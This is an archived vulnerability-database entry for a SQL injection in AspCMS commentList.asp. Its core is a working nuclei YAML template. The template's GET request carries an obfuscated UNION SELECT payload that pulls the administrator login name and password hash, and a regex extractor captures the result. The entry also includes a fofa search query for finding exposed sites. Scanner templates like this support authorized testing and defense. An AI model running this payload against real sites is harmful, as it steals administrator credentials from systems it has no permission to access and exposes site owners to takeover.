---
title: 'aspcms-commentlist-sqli: AspCMS commentList.asp - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: AspCMS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/aspcms-commentlist-sqli.yaml
biupoc_url: https://poc.biu.life/ti/_CqgQOyPvxnZVSgDjwYylVX8-NqbCqy6YpFJlTth6fOynoiCm5EJzxwdIaRWjrbFxk-Q28s7FVUNN5AWL9Pcn_iRCwD401UDV3jjeW3m87E
references:
- https://github.com/emadshanab/goby-poc5/blob/main/AspCMS_commentList.asp_SQLinjection_vulnerability.json
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/cms/AspCMS-commentList.asp-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://exp10it.io/posts/aspcms-sql-injection/
- https://github.com/myh0st/scripts/blob/master/aspcms-commentlist-sqli.py
- https://github.com/emadshanab/goby-poc/blob/main/ASPCMS-commentList.asp-SQLi.json
- https://vulners.com/seebug/SSV:89473
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.6.2
- https://viz.greynoise.io/tags/aspcms-commentlist-asp-sql-injection-attempt/
---

# aspcms-commentlist-sqli: AspCMS commentList.asp - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/_CqgQOyPvxnZVSgDjwYylVX8-NqbCqy6YpFJlTth6fOynoiCm5EJzxwdIaRWjrbFxk-Q28s7FVUNN5AWL9Pcn_iRCwD401UDV3jjeW3m87E) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：AspCMS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

An SQL injection vulnerability has been identified in the commentList.asp file of AspCMS. Exploiting this vulnerability, an attacker can illicitly acquire the administrator's MD5 password.

## PoC

```yaml
id: aspcms-commentlist-sqli

info:
  name: AspCMS commentList.asp - SQL Injection
  author: SleepingBag945
  severity: high
  description: |
    An SQL injection vulnerability has been identified in the commentList.asp file of AspCMS. Exploiting this vulnerability, an attacker can illicitly acquire the administrator's MD5 password.
  reference:
    - https://github.com/PeiQi0/PeiQi-WIKI-Book/blob/main/docs/wiki/cms/AspCMS/AspCMS%20commentList.asp%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
  classification:
    cwe-id: CWE-89
  metadata:
    verified: true
    max-request: 1
    fofa-query: app="ASPCMS"
  tags: aspcms,sqli,unauth,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/plug/comment/commentList.asp?id=-1%20unmasterion%20semasterlect%20top%201%20UserID,GroupID,LoginName,Password,now(),null,1%20%20frmasterom%20{prefix}user"

    extractors:
      - type: regex
        name: admin_password
        group: 1
        regex:
          - "<div class=\"line2\">(.*?)</div>"
    matchers:
      - type: dsl
        dsl:
          - "status_code_1 == 200"
          - "contains(body,'clistbox') && contains(body,'UserID,GroupID,LoginName,Password')"
        condition: and
# digest: 4a0a00473045022100b6cb6beed88a2dd901c401f23ce544a582694318eb7b31f54a864cfdb07f1d7902205947f55b1b84b853fdef7f68a05d61ed599b3f9e81de0949686a595b09ad4967:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_aspcms-commentlist-sqli-aspcms-commentlist-asp-sql-injection.yaml`](../../pocs/2025/2025_aspcms-commentlist-sqli-aspcms-commentlist-asp-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/aspcms-commentlist-sqli.yaml
- https://github.com/emadshanab/goby-poc5/blob/main/AspCMS_commentList.asp_SQLinjection_vulnerability.json
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/cms/AspCMS-commentList.asp-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://exp10it.io/posts/aspcms-sql-injection/
- https://github.com/myh0st/scripts/blob/master/aspcms-commentlist-sqli.py
- https://github.com/emadshanab/goby-poc/blob/main/ASPCMS-commentList.asp-SQLi.json
- https://vulners.com/seebug/SSV:89473
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.6.2
- https://viz.greynoise.io/tags/aspcms-commentlist-asp-sql-injection-attempt/
